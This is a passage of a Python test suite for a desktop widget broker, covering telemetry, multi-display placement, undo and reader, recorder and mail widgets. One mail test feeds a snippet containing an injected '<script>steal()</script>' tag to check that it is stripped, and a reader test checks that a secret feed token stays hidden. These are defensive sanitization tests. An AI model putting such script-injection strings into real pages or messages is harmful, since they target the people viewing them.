            # 80 of the next 100 ticks are busy. A second widget in the same tick shares that reading.
            (root / 'proc/stat').write_text('cpu  460 0 120 1410 110 0 0 0 90 0\ncpu0 1\n')
            clock[0] += 60
            self.assertEqual(source.read()['cpu_pct'], 80)
            clock[0] += 0.2
            self.assertEqual(source.read()['cpu_pct'], 80)
            # After an hour behind a window, the average since the last sample would mislead.
            (root / 'proc/stat').write_text('cpu  460 0 120 9999 110 0 0 0\ncpu0 1\ncpu1 1\n')
            clock[0] += 3600
            self.assertEqual(source.read()['cpu_pct'], 50)

            for packs, level, detail in (
                ((('BAT0', '84', 'Discharging'),), 84, 'On battery'),
                ((('BAT0', '84', 'Not charging'), ('BAT1', '40', 'Charging')), 62, 'Charging'),
                ((('BAT0', '100', 'Full'), ('BAT1', 'broken', 'Unknown')), 100, 'Fully charged'),
            ):
                for pack in packs:
                    self._battery(root, *pack)
                clock[0] += 60
                data = source.read()
                self.assertEqual((data['battery_pct'], data['battery_detail']), (level, detail))

            for name in ('stat', 'loadavg', 'meminfo'):
                (root / 'proc' / name).write_text('nonsense\n')
            clock[0] += 60
            damaged = source.read()
            self.assertEqual((damaged['cpu_pct'], damaged['memory_pct'], damaged['battery_pct']), (None, None, 100))
            self.assertIsNone(widgets.SystemTelemetry(root / 'none', root / 'none').read())

    def test_26_telemetry_gauges_are_live_and_sleep_when_hidden(self) -> None:
        broker = self._bay_broker()
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            broker.telemetry, clock = self._telemetry_fixture(root)
            self._battery(root, 'BAT0', '91', 'Discharging')

            def gauges(row):
                pending, found = [row['tree']], []
                while pending:
                    node = pending.pop(0)
                    pending += node.get('children', [])
                    found += [node] if node['type'] == 'gauge' else []
                return [(g['fullValue'], g['tone']) for g in found]

            for prompt, expected in (('CPU gauge', [('25%', 'accent')]), ('Memory usage gauge', [('75%', 'warning')]),
                                     ('Laptop battery', [('91%', 'success')]),
                                     ('System telemetry', [('25%', 'accent'), ('75%', 'warning')])):
                draft = broker.generate_studio_draft(prompt)
                wid = broker.install_widget(draft['bundle'], output='DP-1')['widget_id']
                row = next(r for r in broker.snapshot_for_ui()['widgets'] if r['widget_id'] == wid)
                self.assertEqual(gauges(row), expected, prompt)
                self.assertEqual(row['provenance']['network'], 'Contacts nobody (offline).')
                self.assertIn('Zero-Process', row['provenance']['chips'])
                self.assertFalse(broker._is_private_widget(broker._placed[wid]))
            placed = list(broker._placed.values())

            def ticked():
                before = [w.wakeup_count for w in placed]
                clock[0] += 60
                broker._on_minute_tick()
                return [w.wakeup_count - n for w, n in zip(placed, before)]

            self.assertEqual(ticked(), [1] * 4)
            broker.set_mock_outputs([self.LAPTOP])
            self.assertEqual(ticked(), [0] * 4)
            broker.set_mock_outputs([self.LAPTOP, self.DESK])
            broker.runtime_dir.mkdir(parents=True, exist_ok=True)
            (broker.runtime_dir / 'locked').touch()
            self.assertEqual(ticked(), [0] * 4)
            (broker.runtime_dir / 'locked').unlink()
            with patch.object(broker, 'compute_occlusion', return_value=False):
                for w in placed:
                    w.occluded = True
                self.assertEqual(ticked(), [0] * 4)

    def test_27_undo_restores_history_scope_and_display(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            options = {'widgets_dir': root / 'widgets', 'runtime_dir': root / 'run', 'out_dir': root / 'out'}
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            broker.set_mock_outputs([self.LAPTOP, self.DESK])
            habit = next(c['bundle'] for c in widgets.builtin_catalog() if c['template_id'] == 'daily-question')
            bookmark = next(c['bundle'] for c in widgets.builtin_catalog() if c['template_id'] == 'work-bookmark')
            wid = broker.install_widget({**habit, 'scene': 'Design'}, output='DP-1', x=312, y=60)['widget_id']
            saved = broker.install_widget(bookmark, output='eDP-1')['widget_id']
            broker._handle_client_op({'op': 'widget_scope', 'widget_id': wid, 'scene': 'Writing',
                                      'moment': 'external_display'})
            today = datetime.now().date()
            history = {'by_day': {(today - timedelta(days=n)).isoformat(): n + 1 for n in range(3)}}
            broker._placed[wid].state = history
            snapshot = {'windows': [{'app_id': 'LumenEditor'}], 'workspace_name': 'Desk 2', 'saved_label': 'Saved 09:12'}
            broker._placed[saved].state = {'snapshot': snapshot}
            before = broker._placed[wid].to_record()
            for target in (wid, saved):
                self.assertTrue(broker.remove_widget(target)['ok'])

            (root / 'run').mkdir(exist_ok=True)
            (root / 'run/locked').touch()
            self.assertFalse(broker.undo_remove_widget()['ok'])
            (root / 'run/locked').unlink()     # A refused undo stays available.
            self.assertEqual(broker.undo_remove_widget()['widget_id'], saved)
            self.assertEqual(broker._placed[saved].state['snapshot'], snapshot)
            self.assertIn('Desk 2', broker._placed[saved].last_good_data['summary'])
            self.assertEqual(broker.undo_remove_widget()['widget_id'], wid)
            self.assertEqual(broker._placed[wid].to_record(), before)
            self.assertEqual(broker._placed[wid].last_good_data['streak'], '3-day streak')
            self.assertEqual(broker.undo_remove_widget()['error'], 'Nothing to undo.')

            broker.shutdown()
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            self.assertEqual({key: broker._placed[wid].to_record()[key] for key in ('scene', 'moment', 'state', 'display_id')},
                             {key: before[key] for key in ('scene', 'moment', 'state', 'display_id')})

    def test_28_clearing_a_scope_forgets_the_designs_own_scope(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            options = {'widgets_dir': root / 'widgets', 'runtime_dir': root / 'run', 'out_dir': root / 'out'}
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            design = {**widgets.builtin_catalog()[0]['bundle'], 'scene': 'Writing', 'moment': 'continuity_paired'}
            wid = broker.install_widget(design)['widget_id']
            self.assertEqual(broker.snapshot_for_ui()['widgets'][0]['scene'], 'Writing')
            broker._handle_client_op({'op': 'widget_scope', 'widget_id': wid, 'scene': '', 'moment': 'always'})

            def scope():
                row = broker.snapshot_for_ui()['widgets'][0]
                return row['scene'], row['moment'], row['visible']
            self.assertEqual(scope(), ('', 'always', True))
            self.assertTrue(broker.reload_widget_from_disk(wid)['ok'])
            self.assertEqual(scope(), ('', 'always', True))
            self.assertTrue(broker.install_widget(broker._placed[wid].bundle, widget_id=wid)['ok'])
            self.assertEqual(scope(), ('', 'always', True))
            broker.shutdown()
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            self.assertEqual(scope(), ('', 'always', True))
            self.assertEqual(design['scene'], 'Writing')

    def test_29_projectcenter_checker_knows_every_primitive(self) -> None:
        import runpy
        checker = Path(__file__).resolve().parents[1] / 'projectcenter/template/Widget/widget_check.py'
        if not checker.is_file():
            self.skipTest('ProjectCenter sources are not mounted')
        fallback = runpy.run_path(str(checker))
        self.assertEqual(set(fallback['TYPES']), widgets.PRIMITIVE_TYPES)
        for item in widgets.builtin_catalog():
            self.assertEqual(fallback['basic_errors'](item['bundle']), [], item['template_id'])

    # ---- display bays ------------------------------------------------------

    LAPTOP = {'name': 'eDP-1', 'display_id': 'edid-laptop', 'label': 'Built-in Display',
              'width': 1440, 'height': 900, 'primary': True}
    DESK = {'name': 'DP-1', 'display_id': 'edid-desk', 'label': 'Desk Monitor',
            'width': 2560, 'height': 1440, 'x': 1440}

    def _bay_broker(self, *outputs, desktop=None) -> widgets.WidgetBroker:
        broker, _root = self._widget_broker(desktop)
        broker.set_mock_outputs(list(outputs or (self.LAPTOP, self.DESK)))
        return broker

    def _place(self, broker, output, x=None, y=None, size='small') -> widgets.PlacedWidget:
        bundle = next(c['bundle'] for c in widgets.builtin_catalog() if size in c['bundle']['sizes']
                      and c['bundle'].get('source', {}).get('type') in ('clock', 'world_clock'))
        result = broker.install_widget(bundle, size=size, output=output, x=x, y=y)
        self.assertTrue(result['ok'], result)
        return broker._placed[result['widget_id']]

    def test_30_displays_have_independent_grids(self) -> None:
        broker = self._bay_broker()
        self.assertEqual([(o['name'], o['primary']) for o in broker.list_active_outputs()],
                         [('eDP-1', True), ('DP-1', False)])
        self.assertEqual(broker.snapshot_for_ui()['outputs'], broker.list_active_outputs())
        laptop, desk = self._place(broker, ''), self._place(broker, 'DP-1')
        self.assertEqual((laptop.output, laptop.display_id), ('eDP-1', 'edid-laptop'))
        self.assertEqual((desk.output, desk.display_id), ('DP-1', 'edid-desk'))
        # Each display starts at its own first free cell, even though the cells overlap numerically.
        self.assertEqual(laptop.y, desk.y)
        self.assertGreater(desk.x, laptop.x)
        self.assertEqual(self._place(broker, 'DP-1').y, desk.y + 192)
        self.assertEqual(broker.snap_position(9999, 9999, 'small', output='eDP-1'), (1248, 636))
        x, y = broker.snap_position(9999, 9999, 'small', output='DP-1')
        self.assertLessEqual(x + 168 + widgets.GRID_GAP, 2560)
        self.assertLessEqual(y + 168 + widgets.GRID_GAP + widgets.DOCK_RESERVATION, 1440)
        self.assertGreater(x, 2300)
        self.assertEqual(broker.snap_position(x, y, 'small', output='DP-1'), (x, y))
        # A disconnected drop target falls back to the primary display.
        self.assertEqual(self._place(broker, 'HDMI-A-9').output, 'eDP-1')

    def test_31_undocked_bay_parks_and_follows_its_monitor(self) -> None:
        broker = self._bay_broker()
        laptop, desk = self._place(broker, 'eDP-1', 24, 60), self._place(broker, 'DP-1', 2040, 1020)
        broker.set_mock_outputs([self.LAPTOP])
        self.assertTrue(desk.parked_display)
        self.assertFalse(laptop.parked_display)
        self.assertEqual((laptop.output, laptop.x, laptop.y), ('eDP-1', 24, 60))
        self.assertEqual((desk.output, desk.display_id, desk.x, desk.y), ('DP-1', 'edid-desk', 2040, 1020))
        row = next(w for w in broker.snapshot_for_ui()['widgets'] if w['widget_id'] == desk.widget_id)
        self.assertEqual((row['parked'], row['visible'], row['display_label']), (True, False, ''))
        wakeups = desk.wakeup_count
        broker._on_minute_tick()
        broker._refresh_all_visible(reason='fs_event')
        broker._on_source_data_event(desk.widget_id)
        broker.toggle_quick_peek()
        broker._on_source_data_event(desk.widget_id)
        broker.toggle_quick_peek()
        self.assertEqual(desk.wakeup_count, wakeups)
        self.assertEqual(broker._handle_client_op({'op': 'widget_move', 'widget_id': desk.widget_id, 'x': 24})['ok'], False)

        # Another monitor in the old port does not take over the bay.
        broker.set_mock_outputs([self.LAPTOP, {**self.DESK, 'display_id': 'edid-projector'}])
        self.assertTrue(desk.parked_display)

        # The same monitor in a different port does.
        broker.set_mock_outputs([self.LAPTOP, {**self.DESK, 'name': 'DP-2'}])
        self.assertFalse(desk.parked_display)
        self.assertEqual((desk.output, desk.x, desk.y), ('DP-2', 2040, 1020))
        self.assertEqual(desk.wakeup_count, wakeups + 1)

        # Neighbors that no longer fit are pulled in without stacking.
        second = self._place(broker, 'DP-2', 2232, 1020)
        broker.set_mock_outputs([self.LAPTOP])
        broker.set_mock_outputs([self.LAPTOP, {**self.DESK, 'name': 'DP-2', 'width': 1920, 'height': 1080}])
        self.assertEqual((desk.x, desk.y), (1728, 804))
        self.assertLessEqual(second.x + 168, 1920)
        self.assertFalse(broker._collides(second.x, second.y, 'small', broker._occupied_rects('DP-2', exclude=second)))

        # Losing every display at once is sleep, not an undock.
        broker.set_mock_outputs([self.LAPTOP])
        broker.output_provider = lambda: []
        broker.refresh_outputs()
        self.assertFalse(laptop.parked_display)

    def test_32_only_parked_widgets_release_the_host_and_undo_keeps_the_bay(self) -> None:
        broker = self._bay_broker()
        desk = self._place(broker, 'DP-1', 2040, 1020)
        self.assertTrue(broker._should_keep_host_alive())
        broker.set_mock_outputs([self.LAPTOP])
        self.assertFalse(broker._should_keep_host_alive())
        broker.toggle_quick_peek()
        self.assertEqual(broker.snapshot_for_ui()['studio_mode'], 'installed')
        broker.remove_widget(desk.widget_id)
        self.assertTrue(broker.undo_remove_widget()['ok'])
        desk = broker._placed[desk.widget_id]
        self.assertEqual((desk.parked_display, desk.display_id, desk.x, desk.y), (True, 'edid-desk', 2040, 1020))
        broker.set_mock_outputs([self.LAPTOP, self.DESK])
        self.assertEqual((desk.parked_display, desk.x, desk.y), (False, 2040, 1020))

    def test_33_identical_monitors_keep_separate_bays(self) -> None:
        left = {**self.DESK, 'display_id': 'edid-twin'}
        right = {**left, 'name': 'DP-2'}
        broker = self._bay_broker(self.LAPTOP, left, right)
        self.assertEqual([o['label'] for o in broker.list_active_outputs()][1:],
                         ['Desk Monitor (DP-1)', 'Desk Monitor (DP-2)'])
        a, b = self._place(broker, 'DP-1', 24, 60), self._place(broker, 'DP-2', 24, 60)
        broker.set_mock_outputs([self.LAPTOP, left])
        self.assertEqual((a.parked_display, a.output, b.parked_display), (False, 'DP-1', True))
        broker.set_mock_outputs([self.LAPTOP, {**left, 'name': 'DP-10'}, {**right, 'name': 'DP-9'}])
        self.assertEqual((a.output, b.output), ('DP-9', 'DP-10'))

    def test_34_occlusion_is_per_display(self) -> None:
        window = {'id': 1, 'app_id': 'LumenEditor', 'output': 'eDP-1', 'maximized': True}
        desktop = SimpleNamespace(switcher=SimpleNamespace(live_windows=[window]))
        broker = self._bay_broker(desktop=desktop)
        laptop, desk = self._place(broker, 'eDP-1', 24, 60), self._place(broker, 'DP-1', 24, 60)
        broker.compute_occlusion()
        self.assertEqual((laptop.occluded, desk.occluded), (True, False))
        # Placement is relative to the usable area of the window's own display.
        window.update(output='DP-1', maximized=False, placement=[1, 2560, 1332, 0, 0, 800, 600])
        broker.compute_occlusion()
        self.assertEqual((laptop.occluded, desk.occluded), (False, True))

    def test_35_move_to_display_and_drop_on_display(self) -> None:
        broker = self._bay_broker()
        w = self._place(broker, 'eDP-1', 24, 60)
        taken = self._place(broker, 'DP-1')
        rpc = {'op': 'widget_set_output', 'widget_id': w.widget_id, 'output': 'DP-1'}
        result = broker._handle_client_op(rpc)
        self.assertEqual((result['ok'], w.output, w.display_id), (True, 'DP-1', 'edid-desk'))
        self.assertNotEqual((w.x, w.y), (taken.x, taken.y))
        self.assertFalse(broker._handle_client_op({**rpc, 'output': 'HDMI-A-9'})['ok'])
        self.assertEqual(w.output, 'DP-1')
        broker._handle_client_op({'op': 'widget_move', 'widget_id': w.widget_id, 'output': 'eDP-1', 'x': 9999, 'y': 60})
        self.assertEqual((w.output, w.display_id, w.x, w.y), ('eDP-1', 'edid-laptop', 1248, 60))

        # Bring Here adopts the display that shows the studio, or the primary one.
        broker.set_mock_outputs([self.LAPTOP])
        self.assertTrue(taken.parked_display)
        self.assertTrue(broker._handle_client_op({**rpc, 'widget_id': taken.widget_id, 'output': ''})['ok'])
        self.assertEqual((taken.parked_display, taken.display_id), (False, 'edid-laptop'))
        broker.set_mock_outputs([self.LAPTOP, self.DESK])
        self.assertEqual(taken.output, 'eDP-1')

        folder = broker.home_dir / 'Projects'
        folder.mkdir()
        dropped = broker._handle_client_op({'op': 'drop_bind', 'paths': [str(folder)], 'output': 'DP-1'})
        self.assertEqual((dropped['output'], dropped['display_id']), ('DP-1', 'edid-desk'))
        pinned = broker._handle_client_op({'op': 'pin_object', 'kind': 'note', 'title': 'A', 'text': 'B', 'output': 'DP-1'})
        self.assertEqual(pinned['output'], 'DP-1')
        self.assertNotEqual((dropped['x'], dropped['y']), (pinned['x'], pinned['y']))

    def test_35b_new_widgets_go_to_the_display_in_use(self) -> None:
        # The second monitor sits to the left of the primary laptop panel.
        laptop = {**self.LAPTOP, 'width': 1536, 'height': 960, 'x': 1920}
        desk = {**self.DESK, 'name': 'DP-9', 'label': 'LEN P24q-20', 'width': 1920, 'height': 1080, 'x': 0}
        editor = {'id': 1, 'app_id': 'LumenEditor', 'output': 'eDP-1', 'focused': False}
        studio = {'id': 2, 'app_id': 'LumenWidgets', 'output': 'DP-9', 'focused': False}
        switcher = SimpleNamespace(live_windows=[])
        broker = self._bay_broker(laptop, desk, desktop=SimpleNamespace(switcher=switcher))
        template = next(c['template_id'] for c in widgets.builtin_catalog())

        def placed(**msg):
            before = set(broker._placed)
            broker._handle_client_op({'op': 'place_template', 'template_id': template, **msg})
            wid, = set(broker._placed) - before
            return broker._placed[wid].output

        self.assertEqual(placed(), 'eDP-1')  # nothing focused: the primary display
        switcher.live_windows = [editor, studio]
        self.assertEqual(placed(), 'DP-9')  # no focus: the display showing the studio
        editor['focused'] = True
        self.assertEqual((placed(), broker.snapshot_for_ui()['placement_output']), ('eDP-1', 'eDP-1'))
        editor['output'] = 'DP-9'
        self.assertEqual((placed(), broker.snapshot_for_ui()['placement_output']), ('DP-9', 'DP-9'))
        self.assertEqual(placed(output='eDP-1'), 'eDP-1')
        self.assertEqual(placed(output='HDMI-A-9'), 'DP-9')
        pinned = broker._handle_client_op({'op': 'pin_object', 'kind': 'note', 'title': 'A', 'text': 'B'})
        self.assertEqual((pinned['output'], pinned['display_id']), ('DP-9', 'edid-desk'))
        editor['output'] = 'HDMI-A-9'  # a window on an unknown display says nothing
        self.assertEqual(broker._preferred_placement_output(), 'DP-9')

        def commit(**msg):
            broker._handle_client_op({'op': 'draft_commit', **msg})
            return list(broker._placed.values())[-1]

        broker.load_into_studio_draft(next(c['bundle'] for c in widgets.builtin_catalog()), None)
        editor['output'] = 'eDP-1'
        self.assertEqual(commit().output, 'eDP-1')
        new = commit(output='DP-9')
        self.assertEqual((new.output, new.display_id), ('DP-9', 'edid-desk'))
        # An edit stays in its cell, whichever display has focus, unless one is named.
        cell = (new.x, new.y)
        broker.show_studio(edit_widget_id=new.widget_id)
        broker._handle_client_op({'op': 'draft_commit'})
        edited = broker._placed[new.widget_id]
        self.assertEqual((edited.output, edited.x, edited.y), ('DP-9', *cell))
        broker.show_studio(edit_widget_id=new.widget_id)
        broker._handle_client_op({'op': 'draft_commit', 'output': 'eDP-1'})
        self.assertEqual(broker._placed[new.widget_id].output, 'eDP-1')

        # The studio is told when its window reaches another display, and only then.
        switcher.live_windows = [{**studio, 'focused': True}]
        with patch.object(broker, '_broadcast') as sent:
            broker._on_compositor_windows_changed(switcher.live_windows)
            broker._on_compositor_windows_changed(switcher.live_windows)
            self.assertEqual([c.args[0]['placement_output'] for c in sent.call_args_list][-1:], ['DP-9'])
            count = sent.call_count
            switcher.live_windows[0]['output'] = 'eDP-1'
            broker._on_compositor_windows_changed(switcher.live_windows)
            self.assertEqual(sent.call_args.args[0]['placement_output'], 'eDP-1')
            self.assertEqual(sent.call_count, count + 1)

    def test_36_registry_upgrade_and_headless_fallback(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            options = {'widgets_dir': root / 'widgets', 'runtime_dir': root / 'run', 'out_dir': root / 'out'}
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            self.assertEqual([(o['name'], o['width'], o['height']) for o in broker.list_active_outputs()], [('', 1440, 900)])
            wids = [self._place(broker, '', 24, 60 + i * 192).widget_id for i in range(3)]
            broker.shutdown()

            # Records written before 0.12 have no display_id and usually an empty output.
            path = root / 'widgets' / 'registry.json'
            registry = json.loads(path.read_text(encoding='utf-8'))
            for record, output in zip(registry['widgets'], ('', 'DP-1', 'DP-7')):
                record.pop('display_id')
                record['output'] = output
            registry['widgets'][1]['x'] = 2040
            path.write_text(json.dumps(registry), encoding='utf-8')
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            legacy, desk, gone = (broker._placed[wid] for wid in wids)
            # Without a real inventory nothing parks, moves or changes identity.
            self.assertEqual([(w.parked_display, w.display_id) for w in (legacy, desk, gone)], [(False, '')] * 3)
            self.assertEqual(desk.x, 2040)
            # Connector names alone bind bays but give no size to clamp against.
            broker._handle_client_op({'op': 'hello', 'outputs': ['eDP-1', 'DP-1']})
            self.assertEqual((legacy.output, legacy.display_id), ('eDP-1', 'connector:eDP-1'))
            self.assertEqual((desk.x, gone.parked_display), (2040, True))
            broker.set_mock_outputs([self.LAPTOP, self.DESK])
            self.assertEqual((legacy.display_id, desk.display_id), ('edid-laptop', 'edid-desk'))
            saved = {r['widget_id']: r for r in json.loads(path.read_text(encoding='utf-8'))['widgets']}
            self.assertEqual((saved[wids[1]]['output'], saved[wids[1]]['display_id']), ('DP-1', 'edid-desk'))
            self.assertEqual(saved[wids[2]]['output'], 'DP-7')
            self.assertNotIn('parked_display', saved[wids[2]])
            # A monitor whose EDID is briefly unreadable keeps its bay and identity.
            broker.set_mock_outputs([self.LAPTOP, {**self.DESK, 'display_id': ''}])
            self.assertEqual((desk.parked_display, desk.display_id), (False, 'edid-desk'))

    @unittest.skipIf(widgets.GLib is None, 'GLib is required')
    def test_37_live_inventory_comes_from_wlr_randr_and_is_cached(self) -> None:
        import displays
        mode = displays.DisplayMode(3840, 2160, 60, current=True)
        heads = [
            displays.DisplayOutput('DP-1', make='Dell', model='U2723QE', serial='7', modes=[mode], x=1440, scale_num=180),
            displays.DisplayOutput('eDP-1', make='BOE', model='NE140', modes=[displays.DisplayMode(1440, 900, 60, current=True)]),
            displays.DisplayOutput('HDMI-A-1', enabled=False, modes=[mode]),
        ]
        desktop = SimpleNamespace(views={})
        with patch.object(displays.WlrRandrBackend, 'query', return_value=heads) as query, \
                patch.object(widgets.WidgetBroker, '_watch_display_topology'):
            broker, _root = self._widget_broker(desktop)
            outputs = broker.list_active_outputs()
            for _ in range(5):
                broker.snapshot_for_ui()
                broker._on_minute_tick()
            broker._handle_client_op({'op': 'hello', 'outputs': ['DP-1', 'eDP-1']})
            query.assert_called_once()
            self.assertEqual([(o['name'], o['label'], o['width'], o['height'], o['primary']) for o in outputs],
                             [('eDP-1', 'Built-in Display', 1440, 900, True), ('DP-1', 'U2723QE', 2560, 1440, False)])
            self.assertEqual(outputs[1]['display_id'], displays.device_key(heads[0]))

            heads.pop(0)
            broker._handle_client_op({'op': 'outputs_changed', 'outputs': ['eDP-1']})
            context = widgets.GLib.MainContext.default()
            _wait_until(lambda: (context.iteration(False), len(broker.list_active_outputs()) == 1)[1], timeout=3, step=0.01)
            self.assertEqual(query.call_count, 2)

    def _producer_broker(self) -> tuple[widgets.WidgetBroker, Path, Mock]:
        for name in ('LUMEN_READER_DATA_DIR', 'LUMEN_RECORDER_DATA_DIR', 'LUMEN_MAIL_DATA_DIR', 'XDG_STATE_HOME'):
            patcher = patch.dict(os.environ)
            patcher.start()
            self.addCleanup(patcher.stop)
            os.environ.pop(name, None)
        opened = Mock()
        broker, root = self._widget_broker(SimpleNamespace(open=opened))
        return broker, root, opened

    def _pin(self, broker: widgets.WidgetBroker, **msg) -> tuple[str, widgets.PlacedWidget]:
        result = broker._handle_client_op({'op': 'pin_object', **msg})
        self.assertTrue(result['ok'], result)
        self.assertEqual(result['validation']['cell_count'], 12)
        self.assertEqual(result['size'], 'wide')
        return result['widget_id'], broker._placed[result['widget_id']]

    def test_38_producer_bundles_validate_and_need_an_explicit_grant(self) -> None:
        for kind, source in widget_producers.KIND_SOURCES.items():
            with self.subTest(kind=kind):
                bundle = widget_producers.build_bundle(kind)
                result = widgets.validate_widget_bundle(bundle)
                self.assertTrue(result['valid'], result['errors'])
                self.assertEqual(result['cell_count'], 12)
                self.assertTrue(all(cell['passed'] for cell in result['cells']))
                self.assertLess(result['elapsed_ms'], 100)
                self.assertIn(source, widgets.PRIVATE_LOCAL_SOURCES)

                networked = {**bundle, 'grants': {**bundle['grants'], 'hosts': ['example.org']}}
                self.assertIn('Taint-isolation', str(widgets.validate_widget_bundle(networked)['errors']))
                ungranted = {**bundle, 'grants': {}}
                self.assertIn('explicit local source grant', str(widgets.validate_widget_bundle(ungranted)['errors']))

    def test_39_reader_feed_follows_the_library_without_its_address(self) -> None:
        broker, root, opened = self._producer_broker()
        library = root / 'reader' / 'Library.plist'
        library.parent.mkdir()

        def save(*articles):
            library.write_bytes(plistlib.dumps({'schemaVersion': 1, 'feeds': [
                {'feedId': 'other', 'title': 'Other', 'articles': []},
                {'feedId': 'f1', 'title': 'Field Notes', 'feedURL': 'https://example.org/rss?token=SECRET',
                 'articles': list(articles)},
            ]}))

        save({'articleId': 'a1', 'title': 'First <b>light</b>\u202e', 'publishedAt': 1000.0, 'read': True},
             {'articleId': 'a2', 'title': 'Second', 'publishedAt': 2000.0, 'read': False})
        wid, card = self._pin(broker, kind='feed', title='Field Notes', feed_id='f1',
                              feed_url='https://example.org/rss?token=SECRET', store_path=str(library),
                              unread_count=9, latest_title='Pinned headline')
        self.assertEqual(card.last_good_data['status'], '1 unread')
        self.assertEqual([row['title'] for row in card.last_good_data['headlines']], ['Second', 'First light'])
        self.assertNotIn('SECRET', json.dumps(broker.snapshot_for_ui()))
        self.assertTrue(broker.perform_widget_action(wid, 'reader.open')['ok'])
        opened.assert_called_once_with('Reader', args=['-SelectArticle', 'a2'])

        save({'articleId': 'a3', 'title': 'Third', 'publishedAt': 3000.0, 'read': True})
        broker._on_source_data_event(wid)
        self.assertEqual(card.last_good_data['status'], 'All read')
        self.assertEqual(card.last_good_data['headlines'][0]['title'], 'Third')

        # A damaged or missing library keeps the pinned fields.
        library.write_bytes(b'<plist><dict>')
        broker._on_source_data_event(wid)
        self.assertEqual(card.last_good_data['headlines'][0]['title'], 'Pinned headline')
        self.assertEqual(card.last_good_data['unread'], 9)
        self.assertEqual(card.last_error, '')

        broker.is_locked = lambda: True
        locked = broker.snapshot_for_ui()['widgets']
        self.assertFalse(any(item['visible'] for item in locked))
        self.assertFalse(broker.perform_widget_action(wid, 'reader.open')['ok'])

    def test_40_recorder_memo_and_quick_capture(self) -> None:
        broker, root, opened = self._producer_broker()
        requests = []
        broker._request_app = lambda *request: requests.append(request)
        quick, quick_card = self._pin(broker, kind='recording', title='Quick Voice Memo', recording_id='', path='',
                                      duration='', excerpt='')
        self.assertEqual(quick_card.last_good_data['title'], 'Quick Voice Memo')
        self.assertEqual(quick_card.last_good_data['detail'], 'Ready to record')
        broker.perform_widget_action(quick, 'recorder.open')
        opened.assert_called_once_with('Recorder', args=None)
        self.assertEqual(requests, [])
        broker.perform_widget_action(quick, 'recorder.new_memo')
        self.assertEqual(requests.pop(), ('Recorder', 'start_recording', {'source': 'microphone'},
                                          ['-CaptureSource', 'microphone', '-StartRecordingOnLaunch']))

        store = root / 'Elsewhere/LumenRecorder'
        store.mkdir(parents=True)
        (store / 'index.json').write_text(json.dumps({'version': 1, 'recordings': [
            {'recording_id': 'r1', 'title': 'Trail plan', 'created_at': 1000, 'formatted_duration': '01:24',
             'segments': [{'text': 'Meet at the  gate.'}, {'text': 'Bring water.'}]},
            {'recording_id': 'r2', 'title': 'Groceries', 'created_at': 2000, 'formatted_duration': '00:09',
             'segments': []},
        ]}), encoding='utf-8')
        pinned, card = self._pin(broker, kind='recording', title='Trail plan', recording_id='r1',
                                 path=str(store / 'recordings/r1.wav'), duration='01:24', excerpt='Meet')
        self.assertEqual(card.settings['store_path'], str(store / 'index.json'))
        self.assertEqual(card.last_good_data['excerpt'], 'Meet at the gate. Bring water.')
        self.assertTrue(card.last_good_data['detail'].startswith('01:24'))
        broker.perform_widget_action(pinned, 'recorder.open')
        self.assertEqual(requests.pop(), ('Recorder', 'open_recording', {'recording_id': 'r1'},
                                          ['-SelectRecording', 'r1']))
        with patch.dict(os.environ, {'LUMEN_RECORDER_DATA_DIR': str(store)}):
            broker._on_source_data_event(quick)
        self.assertEqual(quick_card.last_good_data['label'], 'Latest memo')
        self.assertEqual(quick_card.last_good_data['title'], 'Groceries')

        (store / 'index.json').write_text('{"recordings": []}', encoding='utf-8')
        broker._on_source_data_event(pinned)
        self.assertEqual(card.last_good_data['detail'], 'No longer in Recorder')
        # Another card cannot borrow the button that turns on the microphone.
        clock = self._install_template(broker, 'daily-question')
        broker.perform_widget_action(clock, 'recorder.new_memo')
        self.assertEqual(requests, [])

    def test_41_running_app_is_asked_before_it_is_opened(self) -> None:
        broker, _root, opened = self._producer_broker()
        for reply, expected in (('{"ok": true}', None), ('{"ok": false}', ['-New']), ('broken', ['-New'])):
            with self.subTest(reply=reply):
                opened.reset_mock()
                bus = Mock()
                bus.call_finish.return_value.unpack.return_value = (reply,)
                bus.call.side_effect = lambda *args: args[-1](bus, None)
                with patch.object(widgets.Gio, 'bus_get_sync', return_value=bus):
                    broker._request_app('Recorder', 'start_recording', {}, ['-New'])
                self.assertEqual(bus.call.call_args.args[:4], (
                    'org.lumenstep.recorder', '/org/lumenstep/recorder', 'org.lumenstep.MCP', 'Perform'))
                opened.assert_called_once_with('Recorder', args=expected)

    def test_42_mail_thread_watches_local_mail_and_drafts_replies(self) -> None:
        broker, root, opened = self._producer_broker()
        mailbox = root / 'Mailboxes' / 'Inbox'
        mailbox.parent.mkdir()

        def message(ident, sender, subject, date, body, headers=''):
            return (f'From x@example.org Mon Dec 21 10:00:00 2026\nFrom: {sender}\nSubject: {subject}\n'
                    f'Message-ID: {ident}\nDate: {date}\n{headers}\n{body}\n\n')

        first = message('<one@example.org>', 'Alex Morgan <alex@example.org>', 'Cabin',
                        'Mon, 21 Dec 2026 10:00:00 +0000', 'The cabin is ours.')
        noise = message('<two@example.org>', 'Sam <sam@example.org>', 'Quote',
                        'Wed, 23 Dec 2026 10:00:00 +0000', 'I saw <one@example.org> mentioned.')
        mailbox.write_text(first + noise, encoding='utf-8')
        pin = {'kind': 'mail_thread', 'subject': 'Cabin', 'sender': 'Alex Morgan', 'sender_email': 'alex@example.org',
               'thread_id': '<one@example.org>', 'mailbox_path': str(mailbox),
               'snippet': '<p>Pinned <script>steal()</script>text</p>'}
        wid, card = self._pin(broker, **pin)
        self.assertEqual(card.settings['snippet'], 'Pinned text')
        self.assertEqual(card.last_good_data['snippet'], 'The cabin is ours.')

        reply = message('<three@example.org>', '=?utf-8?q?Zo=C3=AB?= <zoe@example.org>', 'Re: Cabin',
                        'Tue, 22 Dec 2026 10:00:00 +0000', 'I can drive.',
                        'In-Reply-To: <one@example.org>\nReferences: <one@example.org>\n')
        mailbox.write_text(first + noise + reply, encoding='utf-8')
        broker._on_source_data_event(wid)
